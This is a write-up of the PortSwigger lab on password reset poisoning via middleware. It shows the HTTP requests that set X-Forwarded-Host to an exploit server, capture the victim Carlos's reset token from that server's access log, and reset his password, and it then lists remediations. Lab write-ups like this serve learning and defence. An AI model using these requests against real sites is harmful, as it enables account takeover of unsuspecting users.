# Password reset poisoning via middleware

**Category:** Authentication
**Level:** Practitioner
**Mechanism:** `X-Forwarded-Host` poisoning → victim reset-token capture → password reset

**Lab URL:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware

---

## Vulnerability

The password reset flow builds its reset link using the `X-Forwarded-Host` request header without validating that the host is trusted. By setting this header to an attacker-controlled exploit server and requesting a reset for Carlos, the generated email contains a poisoned link. When Carlos follows it, the reset token is sent to the exploit server and appears in its access log.

## Reconnaissance & Exploitation

I submitted a password reset request for my own account and inspected the email delivered to the exploit server's email client. The message showed that the reset link uses the `temp-forgot-password-token` parameter on `/forgot-password`.

I sent the `POST /forgot-password` request to Burp Repeater. The original request was:

```http
POST /forgot-password HTTP/2
Host: 0afc00a903ed942681b70ce7008c00ce.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=wiener
```

I changed the username to Carlos and added an `X-Forwarded-Host` header pointing to my exploit server:

```http
POST /forgot-password HTTP/2
Host: 0afc00a903ed942681b70ce7008c00ce.web-security-academy.net
X-Forwarded-Host: exploit-0a4100cd0324948b81210bf9010f0099.exploit-server.net
Content-Type: application/x-www-form-urlencoded

username=carlos
```

The application accepted the request and returned `HTTP/2 200 OK`. The victim followed the poisoned reset link, causing Carlos's token to appear in the exploit server access log. The log showed a request to `/forgot-password?temp-forgot-password-token=<victim-token>` from the victim address.

I copied the victim token from the access log. In the valid reset link for my own account, I kept the lab host and `/forgot-password` path, and replaced only the `temp-forgot-password-token` value with Carlos's token. I loaded that URL to open the reset form.

I submitted the reset form with the stolen token and matching new passwords:

```http
POST /forgot-password?temp-forgot-password-token=<victim-token> HTTP/2
Host: 0afc00a903ed942681b70ce7008c00ce.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

temp-forgot-password-token=<victim-token>&new-password-1=<new-password>&new-password-2=<new-password>
```

The reset request returned `HTTP/2 302 Found` with `Location: /`. After the redirect, the account page showed that I was logged in as Carlos. The lab banner confirmed **“Congratulations, you solved the lab!”**

## Impact

An attacker can redirect a victim's password reset link to an attacker-controlled host, capture the reset token when the victim follows the link, and take over the victim's account by setting a new password.

## Remediation

- Do not construct security-sensitive links from untrusted `Host`, `X-Forwarded-Host`, or similar request headers.
- Configure trusted proxy hosts explicitly and have the application use a fixed, validated canonical origin when generating password reset links.
- Bind reset tokens to the intended account, make them single-use, and expire them quickly.
- Invalidate existing reset tokens after a password change and notify the account owner.

## References

- **OWASP:** A07:2021 Identification and Authentication Failures
- **CWE:** CWE-640 (Weak Password Recovery Mechanism for Forgotten Password)

## Notes

- The valid reset link from the email client provided the correct lab host and path; I replaced its token with Carlos's token captured in the exploit server access log.
- The access log showed the victim's request to the poisoned exploit-server URL with the token in the query string.
- Reset tokens and session cookies are redacted here because they are temporary credentials.
